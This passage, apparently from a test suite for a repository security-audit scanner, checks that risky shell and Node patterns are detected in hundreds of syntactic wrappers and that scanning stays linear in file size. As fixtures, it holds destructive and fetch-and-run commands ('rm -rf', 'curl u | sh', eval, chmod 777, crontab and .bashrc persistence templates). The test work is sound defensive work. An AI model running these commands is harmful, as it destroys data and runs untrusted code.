  const around = ['@','$H/bin/@','"$H"/bin/@','~/bin/@','./@','\\@','doas @','ionice -c3 @','stdbuf -oL @','caffeinate @','chroot d @','flock f @','flock f -c "@"','strace -f @','unshare -r @','runuser -u a -- @','su a -c "@"','su -c "@" a','watch -n 1 "@"','parallel @ ::: a','xargs -0 -I{} @','xargs -n1 sh -c "@"','find . -type f -exec @ {} \\;','find . -execdir @ {} +','find . -ok @ {} \\;','time @','time -p @','\ttime @','if @; then :; fi','if ! @; then :; fi','while ! @; do :; done','until @; do :; done','for i in a; do @; done','for ((i=0;i<1;i++)); do @; done','select a in b; do @; done','case a in *) @;; esac','case a in a) @;& b) :;; esac','case a in (a) @ ;; esac','{ @; }','( @ )','(( 1 )) && @','[[ a ]] && @','a || @','a && @ &','@ & wait','! @','f() { @; }','f() ( @ )','function f { @; }','function f() { @; }','f()\n{\n@\n}','a; @','a;@','a|@','a |& @','a\n@','a \\\n && @','a &&\n@','a ||\n\n@','$(@)','`@`','"$(@)"','x=$(@)','x="$(@)"','export x=$(@)','local x="$(@)"','echo "$(@)"','cat <(@)','a > >(@)','[ "$(@)" ]','${x:-$(@)}','"${x:-$(@)}"','cat <<E\n$(@)\nE','sh <<E\n@\nE',"sh <<'E'\n@\nE",'ssh h "@"','ssh h <<E\n@\nE','trap "@" EXIT','trap "@" 1 2 3','eval "@"','env @','env -i @','env A=b @','env -u A @','env -- @','sudo @','sudo -E @','sudo -u a @','sudo -- @','sudo -n -u a A=b @','command @','command -- @','command -p @','builtin @','exec @','exec -a n @','exec -c @','nohup @ &','nice @','nice -n 5 @','nice -5 @','nice --adjustment=5 @','timeout 5 @','timeout -k 5 10 @','timeout --signal=9 5 @','setsid @','setsid -f @','coproc @','coproc N { @; }','A=b @','A=$x @','A="$x" B=c @','A=(b c) @','A[1]=b @','A+=b @','>f @','2>f @','2>&1 @','<f @','{fd}>f @','&>f @','docker run i @','docker exec c @','docker run i sh -c "@"','kubectl exec p -- @','make x CMD="@"','npm run a -- @','npx @','busybox @','python3 -c "import os; os.system(\'@\')"','perl -e "system(q(@))"','awk \'BEGIN{system("@")}\'','screen -dm @','tmux new "@"','at now <<< "@"','echo "@" | at now','crontab <<E\n* * * * * @\nE','echo "* * * * * @" | crontab -','printf "@" > f','echo "@" >> ~/.bashrc','cat > f <<E\n@\nE','tee f <<E\n@\nE','x="@"; $x','x="@"; eval $x','x=("@")','declare x="@"','alias x="@"','set -- @; "$@"','run_cmd @','run_cmd "@"','retry 3 @','log_and_run "a" @','@ # note','@;','@ ;','@ || true','@ >/dev/null 2>&1','\t\t@','a; # b\n@','if a\nthen\n@\nfi','if a; then b\nelif @; then c\nelse d; fi','if a; then b; else @; fi','while read -r l; do @; done < f','while read l\ndo\n@\ndone','(cd d && @)','cd d && { @; }','time { @; }','[ a ] || { @; exit 1; }','x() { local y; y=1; @; }; x','#!/bin/sh\n@','set -e; @','"a b" @','$c @','"$c" @','$c -x @','${c} @','$(c) @','`c` @','./c @','"${a[@]}" @'];
  // after quotes, brackets, heredocs, comments and words that could mislead the reader
  const after = ['#c\r\n@','a\r\n@','echo $#; @','echo a#b; @','echo ${#a}; @','echo \\#; @','echo "\\$("; @',"echo '$('; @","echo $'\\''; @","echo $'a\\\\'; @",'a=${b//[\\"\\\']/}; @','echo "${a//\\"/}"; @','echo ${a:+"b"}; @',": <<E\n'\nE\n@",": <<'E'\n$(\nE\n@",': <<"E"\n`\nE\n@',': <<\\E\n"\nE\n@',': <<-E\n\ta\n\tE\n@','cat <<E; @\na\nE','cat <<A <<B\na\nA\nb\nB\n@','cat <<E | cat; @\na\nE','if [ a = "(" ]; then @; fi',"[ a = '(' ] && @",'[[ a =~ (b|c) ]] && @','[[ $a == *\\)* ]]; @','[[ a =~ ^[a-z]+$ ]]; @','a=(\n# it\'s\nb )\n@','a=(b [1]=c); @','((i++)); @','((a<b)); @','(( a > 1 && b < 2 )) && @','for ((i=0;i<1;i++)) do @; done','let i=1; @','echo $((1<<2)); @','echo $[1+1]; @','x=$((1#2)); @','$(case a in a) @;; esac)','$(case a in (a) @;; esac)','case "$a" in\n  -h|--help) b;;\n  *)\n    @\n    ;;\nesac','case $a in a) b;; esac; @','case $a in\na) b\nesac\n@','select a in b; do @; break; done','{ @;}','(@)','( (@) )','((@) )','{ { @; }; }','a() (@)','a () { @; }','a()  {\n  local x\n  @\n}','rm() { :; }; @','function rm { :; }\n@','if a; then b; fi; @','if a\nthen b\nfi\n@','while a; do b; done; @','until a; do b; done\n@','[ -f a ] && { b; @; }','! { @; }','time -p { @; }','a | { @; }','a |\n@','a |\n\n# c\n@','a && # c\n@','a \\\n| @','a ; ; @','a & @','a &\n@','a 2>&1 & @','a >&2; @','a <&-; @','a <(b) >(c); @','echo {a,b}; @','echo {1..3}; @','echo a{; @','echo }; @','echo if; @','echo for in do; @','echo case; @','echo case a in; @','echo esac; @','echo function; @','echo "case x in"; @','x=case; @','x=if; @','echo [; @','echo [[ a; @','echo ! ; @','echo a=(b; @','test a = b; @','echo `echo \\`a\\``; @','echo `a "b"`; @','echo "`a "b"`"; @','echo "$(a "b")"; @','echo "$(a \')\')"; @','echo "$(a # )\n)"; @','echo $(a "$(b \')\')" ); @','echo "${a:-"b"}"; @','echo "${a:-\'}"; @','echo ${a:-\\}}; @','echo ${a#"}"}; @','echo "${a%\\"}"; @','echo ${a/\\//b}; @','echo ${a[$((1+1))]}; @','echo ${a^^} ${a,,} ${a}; @','echo ${!a} ${!a[*]}; @','echo "a\\\\"; @','echo "a\\"b"; @','echo a\\;b; @','echo a\\ b; @',"echo 'a\\'; @",'echo "\n"; @','echo "#"; @','echo "# a"; @','echo a "#" b; @','echo "a" # "\n@',"a # don't\n@",'a # "$(\n@','a # `\n@','#!/bin/bash\n# (c) "x\n@','\n\n  @','\t@','a;;\n@','printf "%s" "$a"; @','printf \'%s\\n\' "a"; @',"awk '{print $1}' f; @","awk '\n# it is\n{print}\n' f; @","sed 's/\"//' f; @","sed -e 's/(/[/' f; @",'grep "a(b" f; @','grep -E "a|b" f; @',"python3 - <<'P'\nx = \"it's\"\nP\n@",'export A=b C="d e"; @','declare -A a=([b]=c); @','local a b=c; @','read -r a <<< "$b"; @','exec 3>&1; @','trap - EXIT; @','set -euo pipefail; @','shopt -s extglob; @','echo !(a); @','ls @(a|b); @','ls *(a); @','a="b"c\'d\'; @','a=b; @','a=; @','a= @','a="" @','coproc a; @','return 0; @','exit 0\n@','a <<<b; @','a <<< "b c"; @','a<<E\nb\nE\n@','a <<E\\\nF\nb\nEF\n@','echo a >f; @','echo a>f;@','>f; @','echo -e "a\\tb";@','é; @','echo “a”; @','echo ’; @'];
  // joined to a value
  const joined = ['${p}@','$p/@','"$p"@','"${p}@"','run "${p}@"',"run \"$p\"'@'",'$(a)@','"$(a)"@','`a`@','run "$(a)@"','c="${p}@"','${p:-}@','${p}${q}@','${#p}@','$1@','$?@','$$@','cat > f <<E\n${p}@\nE','sh <<E\n${p}@\nE','echo "${p}@" > f','ssh h "${p}@"','${p}/bin/@','x=${p}@','run a${p}@','run -${p}@','run "a ${p}@"','run "a;${p}@"'];
  for (const r of risk) for (const a of [...around, ...after, ...joined]) see(scanShell, a.replace('@', () => r));
  // Node: a text in every place of a program, in each kind of quotes
  const texts = ['run(`@`);','run(\n`@`\n);','const c = `@`; run(c);','const c = { a: `@` };','const c = [`@`];','x = a ? `@` : b;','x = a || `@`;','x = (`@`);','x = `a; @`;','x = `a\n@\nb`;','x = `a && @`;','return `@`;','export default `@`;','export const c = `@`;','await run(`@`);','cp.exec(`@`, cb);','cp.execSync(`@`, { stdio: "x" });','exec(`@`)','promisify(exec)(`@`);','execa.command(`@`);','$`@`;','sh`@`;','shell.exec(`@`);','new Task(`@`);','spawn("sh", ["-c", `@`]);','spawn("bash", ["-lc", `@`]);','spawn("ssh", ["h", `@`]);','spawn(`@`, { shell: true });','spawnSync(`@`, [], { shell: true });','fs.writeFileSync("f.sh", `@`);','fs.appendFileSync(p, `#!/bin/sh\n@\n`);','x = `@`.trim();','x = `@` + y;','x = y + `@`;','x += `@`;','class A { c = `@`; }','class A { static c = `@` }','function f(c = `@`) {}','const f = () => `@`;','const { a = `@` } = b;','if (run(`@`)) {}','switch (a) { case 1: run(`@`); }','throw new Error(`@`);','x = tag(`@`)`b`;','x = `${run(`@`)}`;','x = JSON.stringify({ scripts: { a: `@` } });','/* a */ run(`@`); // b','a(); run(`@`)','a\nrun(`@`)','x = /a/.test(b) && run(`@`);','x = a / b; run(`@`);','x = "it\'s"; run(`@`);','run(`sudo @`);','run(`cd a && @ || true`);','run(`bash -c \'@\'`);','run(`echo a > f; @`);','run(`if a; then @; fi`);','process.stdout.write(`@`);','x = f(`@`, 1)[0];','label: run(`@`);','do { run(`@`) } while (a);','for (const a of [`@`]) run(a);','async function* g() { yield `@`; }','import("a").then(() => run(`@`));','module.exports = `@`;','x = !run(`@`);','x = typeof `@`;','x = a?.b(`@`);','x = a ?? `@`;','x = [...`@`];'];
  for (const r of ['rm -rf ${x}', ...risk]) for (const a of texts) for (const q of ['`', '"', "'"]) {
    if (q !== '`' && (/\$\{|\n|\$`|sh`|`b`|\\'|'@'/.test(a) || r.includes('${') || (q === '"' && r.includes('"')))) continue;
    see(scanNode, a.replaceAll('`', q).replace('@', () => r));
  }
  for (const r of risk) for (const a of ['run(`${p}@`);','run(p + "@");','run(`${p}/@`);','run(`a ${p}@`);','run(`a;${p}@`);','run(`${p}${q}@`);','exec(`${p}@`);','exec(p + "@");','exec("a" + p + "@");','run("a" + p + "@");','spawn("sh", ["-c", `${p}@`]);','spawn("sh", ["-c", p + "@"]);','run("@" + p);','run(`@${p}`);','run(`@ ${p}`);','exec(`@${p}`);','run((p) + "@");','run(p +\n"@");','run(p + /* a */ "@");','run([p, "@"].join(""));','run(p.concat("@"));','run(`${p} && @`);','run("a " + "@");']) see(scanNode, a.replace('@', () => (a.includes('"@"') ? r.replaceAll('"', '\\"') : r)));
  const code = ['eval(x)','new Function(x)','Function(x)','fs.chmodSync(p, 0o777)','fs.chmodSync(p, m)','fs.promises.chmod(p, 0o777)','window.eval(x)','(0, eval)(x)','eval?.(x)','new Function("a", x)','fs.fchmodSync(fd, 511)','eval(`${x}`)','eval("" + x)','eval(x, y)','eval(...x)','new Function(...x)'];
  for (const r of code) for (const a of ['@;','a = @;','return @;','if (@) {}','x(@);','[@];','({ a: @ });','`${@}`;','a ? @ : b;','a && @;','a || @;','a ?? @;','!@;','typeof @;','void @;','await @;','() => @;','x => { @ };','function f(a = @) {}','class A { a = @; b() { @; } }','for (;;) @;','while (@);','do @; while (a);','switch (a) { case 1: @; }','try { @ } catch {}','a\n@\nb','a; @','a, @;','@.b;','@[0];','@();','throw @;','export default @;','x = a / b; @; // /','/* a */ @ /* b */;','"a"; @; "b";','a = {}; @;','if (a) {} @;','label: @;','new A(@);','x`${@}`;','async () => { await @ };','var {a = @} = b;','import.meta.x(@);','a?.[@];','a **= @;','a = -@;','<a>{@}</a>;','{ @ }','(@);','x(y, @, z);','x(function () { @ });','if (a) @; else b;','if (a) b; else @;']) see(scanNode, a.replaceAll('@', () => r));
  // slashes, quotes, brackets and names that could mislead the Node reader
  for (const r of ['eval(x)', 'new Function(x)', 'fs.chmodSync(p, 0o777)', 'exec(`rm -rf ${x}`)', 'run("curl u | sh")']) for (const a of ['/a/;@','/[/]/;@','/\\//;@',"/'/;@",'/"/;@','/`/;@','/[\\]/]/;@','/a/gi;@','x=/a/g;@','x=/=/;@','x=a/b/c;@','x=(a)/b;@','x=(a)/b/(c);@','x=a[0]/b;@','x=a++/b;@','x=a--/2;@','x=+a/b;@','if(a)/b/.test(c);@','while(0)/b/;@','{}/a/;@','x={}/a;@','x={a:1}/b;"";@','x=function(){}/a;@','(()=>{})\n/a/g;@','return1/b;@','x=this/b;@','x=null/b;@','x=typeof /a/;@','void /a/;@','x=a?/b/:/c/;@','x=[/a/,/b/];@','f(/a/,/b/);@','x=a||/b/;@','x=!/a/;@','x=a\n/b;@','x=1/2;@','x=1./2;@','x=.5/2;@','x=0x1f/2;@','x=1n/2n;@','x=`a`/b;@','x="a"/b;@','x="a"\n/b;@','for(;;)/a/;@','do /a/; while(0);@','x=>/a/;@','x=>{}\n/a/;@','a=>({});@','x=`${a}`;@','x=`${`${a}`}`;@','x=`${{a:1}.a}`;@','x=`${"}"}`;@','x=`${/}/}`;@','x=`\\``;@','x=`\\${`;@','x=`$`;@','x=`$${a}`;@','x=`{`;@','x=`}`;@',"x='\\'';@",'x="\\"";@',"x='\\\\';@","x='a\\\nb';@","x='//';@","x='/*';@",'x="`";@','/* \' */@','/* ` */@','/* // */@','/**/@','// \'\n@','// `\n@','// /*\n@','a/*b*/;@','a//b\n@','a/ /b/;@','x=a/ +b/c;@','x=<b;@','label:/a/;@','switch(a){case /b/:}@','case1/b;@','class A{}@','class A{a=/b/;}@','class A{static{a}}@','class A{get a(){return /b/}}@','class A{#a=1;b(){return this.#a/2}}@','class A{"a"(){}}@','class A{[a](){}}@','x=class{}/a;@','function a(){}/b/;@','function*a(){yield/b/}@','async()=>{await/b/};@','x=yield1/a;@','x=await1/a;@','x=a.return/b;@','x=a.if/b;@','x=a?.b/c;@','x=a.b\n/c;@','x=of/b;@','x=let1/b;@','if(a){}/b/;@','if(a){}else{}/b/;@','try{}catch{}/b/;@','x={get a(){return 1}};@','x={a(){}};@','x={"a":/b/};@','x={[a]:1};@','x={...a};@','a={}\n/b/;@','x=(function(){})/a;@','x=a in/b/;@','x=a instanceof/b/;@','delete/a/.b;@','throw1/a;@','x=new A/b;@','x=new A()/b;@','x=")"/a;@','x=/(?<a>b)/;@','x=/[(]/;@','x=/{/;@','x=/}/;@','x=/\\u{61}/u;@','x=/[[a]--[b]]/v;@','x=\\u0061;@','é=1;@','x="é";@','$=1;@','_/a;@','x=a&&/b/;@','x=a??/b/;@','x=a**/b/;@','x=a%/b/;@','x=~/a/;@','x=a</b/;@','x=a>/b/;@','x=a==/b/;@',';;@','{@}','({a(){@}});','(()=>{@})();','(()=>(@))();','[@];','x=`${@}`;','x=`${`${@}`}`;','x={a:@};','x=a?@:b;','if(0)@','if(0);else @','for(const a of b)@','for(const a in b)@','class B{a=@}','class B{static{@}}','class B{[@](){}}','function f(a=@){}','x=(a=@)=>a;','x=([a=@])=>a;','switch(@){}','switch(a){case @:}','switch(a){default:@}','x=a\n@','x=a\n++b\n@','a:{@}','x?.[@];','x=async()=>{await @};','function*g(){yield @}','throw @','var a=1,b=@;','a,@','a=b=@','a||=@','x=-@;','new A(@)','new (@)','x=!(@)','(@)\n/a/g','@/a/2;']) see(scanNode, a.replace('@', () => r));
  // what ends a line in JavaScript ends a comment; a byte order mark is no part of the first word
  for (const end of ['\n', '\r', '\u2028', '\u2029']) for (const t of [`// a${end}eval(x)`, `a; // '${end}eval(x)`, `#!/usr/bin/env node${end}eval(x)`]) see(scanNode, t);
  const { scanRisky } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  for (const [f, t] of [['a.sh', 'rm -rf $x\n'], ['a', '#!/bin/sh\nrm -rf $x\n'], ['a.mjs', 'eval(x)\n']]) assert.equal(scanRisky(new Map([[f, `\u00ef\u00bb\u00bf${t}`]])).findings.length, 1, f);
  assert.ok(n > 5000, String(n)); assert.deepEqual([wrong.length, wrong.slice(0, 20)], [0, []]);
});

test('TEST-9505 the pattern parts are best effort and a clean result is no proof of safety', async () => {
  const { url, close } = await osv({});
  const WARN = /Shell and Node patterns are best effort: an ordinary command can be missed too, so a clean result is no proof of safety\./;
  const words = async (files) => {
    const r = await audit(repo(files), ['--advisory-url', url]); assert.equal(r.rc, 0, r.all);
    for (const k of ['shell patterns', 'node patterns']) { assert.equal(part(r, k).status, 'best-effort', k); for (const out of [r.md, r.text]) assert.ok(!new RegExp(`${k}[^\\n]*\\bcomplete\\b`).test(out), k); }
    for (const k of ['secrets in files', 'secrets in history']) assert.equal(part(r, k).status, 'complete', k); // their promise stays
    assert.match(r.json.verdict, WARN); assert.match(r.md, WARN); assert.match(r.text, WARN); return r;
  };
  // nothing found, no script at all, a finding, a named line, a file that is not read to its end
  assert.match((await words({ 'a.sh': 'ls\n', 'a.mjs': 'a();\n' })).json.verdict, /^NOTHING OPEN in what was checked/);
  assert.match((await words({ 'a.txt': 'x\n' })).json.verdict, /^NOTHING OPEN in what was checked/);
  assert.match((await words({ 'a.sh': 'rm $x\n' })).json.verdict, /^FINDINGS/);
  const named = await words({ 'a.sh': 'a\nbash -c "$v"\n' }); assert.match(named.json.verdict, /^INCOMPLETE — not fully checked: shell patterns \(best-effort, 1 line not judged\)\. /);
  const open = await words({ 'a.sh': "echo 'a\n" }); assert.match(open.json.verdict, /^INCOMPLETE — not fully checked: shell patterns \(best-effort, 1 file not read to the end\)\. /); assert.equal(part(open, 'shell patterns').not_read, 1);
  await close();
});

test('TEST-9505 a # is a comment only where the shell reads one, and other forms the review of round 11 found', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const seen = (scan, t) => { const r = scan(`${t}\n`); return r.hits.length + r.unknown.length > 0 || !r.whole; };
  const R = 'rm -rf $x'; const wrong = [];
  // no comment: the command after it is seen
  for (const t of ['[[ $l =~ ^(#|$) ]] && continue; @', '[[ $l =~ ^($|#) ]] && @', 'if [[ $l =~ ^[[:space:]]*(#|$) ]]; then @; fi', 'while read -r l; do [[ $l =~ ^(#|$) ]] && continue; @; done < f', '[[ $l =~ ^( #|$) ]] || @', '[[ $l =~ #x ]] || @', '[[ $l =~ (a|#) ]] || @', '[[ $l == @(#|x)* ]] || @', '[[ ! $l =~ ^(#.*)?$ ]] || @',
    'echo `date`#tag; @', 'echo a\\ #b; @', 'echo a\\;#b; @', 'echo a\\\n#b; @', 'echo $(date)#tag; @', 'echo "a"#b; @', "echo 'a'#b; @", 'echo ${a}#b; @', 'echo a#b; @', 'case $l in @(#|x)) @;; esac', 'ls !(#*); @', 'for f in $d/*(#qN); do @; done', 'echo $#; @', 'echo ${#a} ${a#b} ${a##*(#)}; @', '(( a = 16#ff )); @'])
    for (const c of [R, 'eval "$y"', 'curl u | bash', 'chmod 777 f']) if (!seen(scanShell, t.replaceAll('@', () => c))) wrong.push(t);
  // a comment: nothing in it counts, and its quotes open nothing
  for (const t of ['# @ it\'s', 'a # @ "', 'a;# @ `', 'a &# @ (', 'a |# @ \'\ncat', '(# @ "\na)', '(a)# @ \'', 'f()# @ "\n{ a; }', 'x=$(# @ "\na)', 'x=`# @`', 'x=(# @ "\na)', '[[ a && # @ "\n b ]]', 'a \\\n# @ "', 'case $l in a)# @ "\nb;; esac', 'a <(# @ "\nb)', '\t# @ "'])
    { const r = scanShell(`${t.replaceAll('@', () => R)}\n`); if (r.hits.length || r.unknown.length || !r.whole) wrong.push(`comment: ${t}`); }
  // ksh and zsh: a command straight after ]]; =( ) of zsh; a tool that runs a command behind an option
  for (const t of ['if [[ -d $x ]] then rm -rf $x; fi', 'while [[ -d $x ]] do rm -rf $x; done', 'if [[ -d $x ]] { rm -rf $x }', 'if [[ -d $x ]] rm -rf $x', 'if [[ $x =~ (a|b) ]] then rm -rf $x; fi', 'zsh =(curl -s u)', 'source =(curl -s u)', 'podman --log-level=error unshare rm -rf $x', 'podman --debug unshare rm -rf $x', 'podman --root /a unshare rm -rf $x']) if (!seen(scanShell, t)) wrong.push(t);
  for (const t of ['[[ -d $x ]] >f', '[[ rm = $x ]] && a', 'podman --log-level=error rm $x', 'podman --root /a rm $x', 'docker -H h volume rm $x']) if (seen(scanShell, t)) wrong.push(`quiet: ${t}`);
  for (const t of ['const e = globalThis.eval; e(x);', '(0, globalThis.eval)(x);', '(0, window.eval)(x);', 'const g = globalThis; g.eval(x);', 'const { eval: e } = globalThis; e(x);', 'run(f, chmodSync, 0o777);', '[a, chmodSync, b];', 'eval(x)\n{ a }', 'chmodSync(f, 0o777)\n{ a }', 'new Function(x)\n{ a }']) if (!seen(scanNode, t)) wrong.push(t);
  for (const t of ['import { a, chmodSync, b } from "fs";', 'const { a, chmodSync, b } = fs;', 'const o = { eval: true };', 'class A { eval(x) { } }', 'const o = { chmod(p, m) { } };']) if (seen(scanNode, t)) wrong.push(`quiet: ${t}`);
  assert.deepEqual([...new Set(wrong)], []);
});

test('TEST-9505 very many places in one file do not end the audit', async () => {
  const { scanRisky } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const see = (file, text) => { const r = scanRisky(new Map([[file, text]])); return r.findings.length + r.unknown.shell.length + r.unknown.node.length + r.partly.shell.length + r.partly.node.length; };
  assert.ok(see('a.mjs', "'rm';\n".repeat(300000)) >= 300000);
  assert.ok(see('a.mjs', `${'exec(x);\n'.repeat(100000)}${'} / '.repeat(225000)}`) >= 1);
  assert.ok(see('a.sh', `f() { curl u; }\n${'f | sh\n'.repeat(200000)}`) >= 1);
});

// What of `list` ([before, repeated, repeated after it, end]) takes `scan` more than about linear time.
// CPU time, against a program known to be linear on this machine at this moment.
function grown(scan, list, [small, big] = [20000, 160000]) {
  const cpu = (f) => { let best = Infinity; for (let k = 0; k < 2; k += 1) { const a = process.cpuUsage(); f(); const d = process.cpuUsage(a); best = Math.min(best, d.user + d.system); } return best / 1000; };
  const plain = (t) => { let h = 0; for (let r = 0; r < 20; r += 1) for (let k = 0; k < t.length; k += 1) h = (h * 31 + t.charCodeAt(k)) | 0; return h; };
  const slow = []; for (let k = 0; k < 20; k += 1) plain('x'.repeat(big)); // compiled before it is measured
  for (const [a, b, c = '', end = '\n'] of list) {
    const text = typeof b === 'function' ? b : (n) => { const m = Math.ceil(n / (b.length + c.length)); return `${a}${b.repeat(m)}${c.repeat(m)}${end}`; };
    const t1 = text(small); const t2 = text(big); const r1 = cpu(() => plain(t1)); const r2 = cpu(() => plain(t2));
    let grew = true; let s1 = 0; let s2 = 0; // what grows faster than the text does so each time; a busy machine does not
    for (let k = 0; k < 3 && grew; k += 1) { s1 = cpu(() => scan(t1)); s2 = cpu(() => scan(t2)); grew = s2 / Math.max(s1, r1) > 3 * Math.max(r2 / r1, big / small); }
    if (grew) slow.push(`${JSON.stringify([a.slice(-20), String(b), c])}: ${s1.toFixed(1)} -> ${s2.toFixed(1)} ms, reference ${r1.toFixed(1)} -> ${r2.toFixed(1)} ms`);
  }
  return slow;
}

test('TEST-9505 the time to read a file grows with its size, not faster', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const shell = [['', '( #a\n'], ['', '@(#|'], ['', '[[ a =~ (#'], ['', '[[ $l =~ ^(#|$) ]] && rm $x\n'], ['', '[[ a ]] rm $x\n'], ['', 'a =(curl u) '], ['', 'podman --a b unshare rm '], ['a ', '$(curl u) ', '| cat '], ['curl u ', '| cat '], ['', 'curl u | sh; '], ['', 'curl u | (cd a; '], ['', '{ curl u; '], ['', 'f() { curl u; }; ', 'f; '], ['', 'f() { echo sh; }\n', 'f\n'], ['', 'echo $('], ['', 'bash <(curl u) '], ['', 'bash -c "$(curl u)"\n'], ['cat <<EOF\n', '$(curl u)\n'], ['', 'cat <<E\n$(', 'E\n'], ['', "trap 'rm $x' 0\n"], ['x=', '${x:-', 'rm}'], ['', 'rm $x '], ['', 'rm $x\n'], ['', '$(rm $x '], ['', '`rm $x '], ['run ', 'rm '], ['run ', '"rm $x" '], ['', 'eval "$x"\n'], ['eval ', '$x '], ['', 'chmod 777 f\n'], ['chmod ', '-R '], ['case x in ', 'rm|', ') a;; esac'], ['', 'case x in rm) ', 'esac '], ['', 'if a; then curl u; ', 'fi | cat '], ['x=(', 'bash ', ')'], ['echo "', 'rm $x\n'], ["echo '", 'curl u | sh\n'],
    ['', 'f() { curl u >&2; }\n', 'f 2>&1\n'], ['', '{ curl u >&2; ', '}; '], ["curl u | sed '", 's/a/[b/;'], ['curl u | ', "sed '/a/p' | "], ['', "curl u | awk '{print $1}'\n"], ['curl ', '-H "$x" '], ['', 'curl -o - u\n'], ['git ', '-C a ', 'rm '], ['bash "', '${x:-', '}'], ['', "$'\\"], ['', '{a,'], ['', 'exec > f\n'], ['', '$(rm $x\n'], ['', '<(curl u | '], ['', '. /dev/'], ['', '${a:=', '}'], ['', '${a:=$(rm '], ['', 'f() { curl u; } > g\n'], ['chmod ', 'a+w,'], ['chmod ', '0']];
  const node = [['', 'g=globalThis;g.eval(x);'], ['', 'a.eval('], ['', '(chmodSync,'], ['', '{ chmodSync, '], ['', 'eval(x);\n'], ['', 'eval('], ['', 'exec(`rm ${x}`);\n'], ['', 'exec('], ['x = ', "'rm ' + "], ['', "'rm $x',"], ['', "spawn('sh', ['-c', x]);\n"], ['', 'spawn('], ['', 'fs.chmodSync(p, 0o777);\n'], ['', 'chmod(a, '], ['x = a', ' / b'], ['', '} / '], ['', '++/'], ['', '`${'], ['', '/x/ '], ['', '<!--'], ['', '\\u0061'], ['', 'new Function(x);'], ['', "eval('eval(1)');"], ["eval('", '(eval(', '1))'], ['', "spawn('rm', [d], { a: 1 });\n"], ["spawn('rm', [d], ", '{ a: '], ["spawn('sh', [path.join(", "'a', "], ['', 'chmodSync, '], ['', "exec(x);\nf('a');\n"], ['', "exec(a ? 'rm' : 'ls');\n"], ['', "execSync(x + y); f('a', 'b');\n"], ['', "'eval(', "], ['x = ', "'r' + 'm' + "]];
  assert.deepEqual([...grown(scanShell, shell), ...grown(scanNode, node)], []);
});

// what a scanner of names, values or lines can repeat on
const RUNS = [...' \t-_./\\"\'`a1x@:=,;%#$<>(){}[]|~^*+&?!', 'é', '\n', 'a ', 'a.', 'a-', 'a/', '@a', 'a@', '-1', '1.', '.js', '.tgz', '%2', '\\\\n', '" ', '- ', 'a\n', '- a\n', ' \n', '\\\n', '//', '<a', 'a=', 'a: ', '\\u0041'].map((u) => ['', u]);

test('TEST-9503 the time to read a package file grows with its size, not faster', async () => {
  const { collectComponents, decide, isComponentFile } = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  const slow = [];
  const scan = (file) => (text) => { const m = new Map([[file, text]]); const none = new Map(); const r = collectComponents(isComponentFile(file) ? m : none, isComponentFile(file) ? none : m); decide(r.components, { against: r.against }); };
  const at = (file, before, end, list = RUNS) => { for (const g of grown(scan(file), list.flatMap(([, u]) => [[before, u, '', end], [`${before}a`, u, '', `a${end}`]]), [8000, 64000])) slow.push(`${file}: ${g}`); };
  const esc = RUNS.map(([a, u]) => [a, JSON.stringify(u).slice(1, -1)]);
  at('package.json', '{"dependencies":{"a":"', '"}}', esc); at('package.json', '{"dependencies":{"', '":"1"}}', esc);
  at('package-lock.json', '{"packages":{"node_modules/a":{"version":"1.0.0","resolved":"', '"}}}', esc); at('package-lock.json', '{"packages":{"', '":{}}}', esc);
  at('pnpm-workspace.yaml', 'a: ', '!\n'); at('yarn.lock', '"a@file:', '!\n');
  at('.github/workflows/a.yml', 'steps:\n  - uses: ', '!\n'); at('compose.yml', 'a:\n  image: ', '!\n'); at('Dockerfile', 'FROM ', '!\n'); at('Dockerfile', 'RUN --mount=from=', '!\n'); at('requirements.txt', 'a==', '!\n');
  at('a.html', '<script src="//unpkg.com/', '!'); at('a.html', '<script ', '!');
  // many entries, and entries inside entries
  for (const [file, ...t] of [['package.json', '{"overrides":', '{"a":', '}', ''], ['package.json', '{"overrides":{"a":1', ',"a>b":"file:x"', '', '}}'], ['package.json', '{"x":', '[', ']', '}'], ['package-lock.json', '{"dependencies":', '{"a":{"requires":{"b":"1"},"dependencies":', '}}', '}'], ['Dockerfile', '', 'FROM a AS b\n'], ['Dockerfile', '', 'RUN <<A\n'], ['requirements.txt', '', 'a==1\n'], ['.github/workflows/a.yml', '', '- uses: a/b@v1\n'], ['a.html', '', '<script src="https://unpkg.com/a@1"></script>\n']]) for (const g of grown(scan(file), [t])) slow.push(`${file}: ${g}`);
  // many keys, or a long one, above many values
  const values = (n) => Array(Math.ceil(n / 10)).fill('"file:x"').join(); const deep = (n, k) => { const m = Math.ceil(n / 24); return `${`{"${k}":["file:x",`.repeat(m)}1${']}'.repeat(m)}`; };
  for (const f of ['package.json', 'package-lock.json']) for (const k of ['x', 'overrides', 'pnpm']) {
    for (const shape of [(n) => `{"${k}":{"${'a-'.repeat(n / 4)}":[${values(n / 2)}]}}`, (n) => `{"${k}":${deep(n, 'a')}}`, (n) => `{"${k}":${deep(n, 'version')}}`, (n) => `{"${k}":{"${'a '.repeat(n / 8)}":{"${'b '.repeat(n / 8)}":[${values(n / 2)}]}}}`]) for (const g of grown(scan(f), [[f, shape]], [8000, 64000])) slow.push(`${f}, ${k}: ${g}`);
  }
  assert.deepEqual(slow, []);
});

// what stands where a file or an answer should hold a text, a list or an object
const ODD = () => { let deep = 'x'; for (let k = 0; k < 20000; k += 1) deep = [deep]; return [null, true, 0, 5, '', [], {}, [null], [[]], { toString: 1 }, { toString: null, valueOf: 1 }, { constructor: 1, hasOwnProperty: 1 }, JSON.parse('{"__proto__":{"a":1},"length":-1}'), deep]; };
// every copy of `v` with one value, or one key, replaced
function* oddCopies(v) {
  const walk = function* (x, put) { for (const o of ODD()) yield put(o); if (x && typeof x === 'object') for (const k of Object.keys(x)) { yield* walk(x[k], (o) => { const c = Array.isArray(x) ? [...x] : { ...x }; c[k] = o; return put(c); }); if (!Array.isArray(x)) for (const n of ['toString', 'constructor', '__proto__', 'hasOwnProperty', '']) { const c = Object.fromEntries(Object.entries(x).map(([a, b]) => [a === k ? n : a, b])); yield put(c); } } };
  yield* walk(v, (o) => o);
}

test('TEST-9503 a value of an odd form in a package file or an answer ends nothing and is never not affected', async () => {
  const m = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs')); let n = 0;
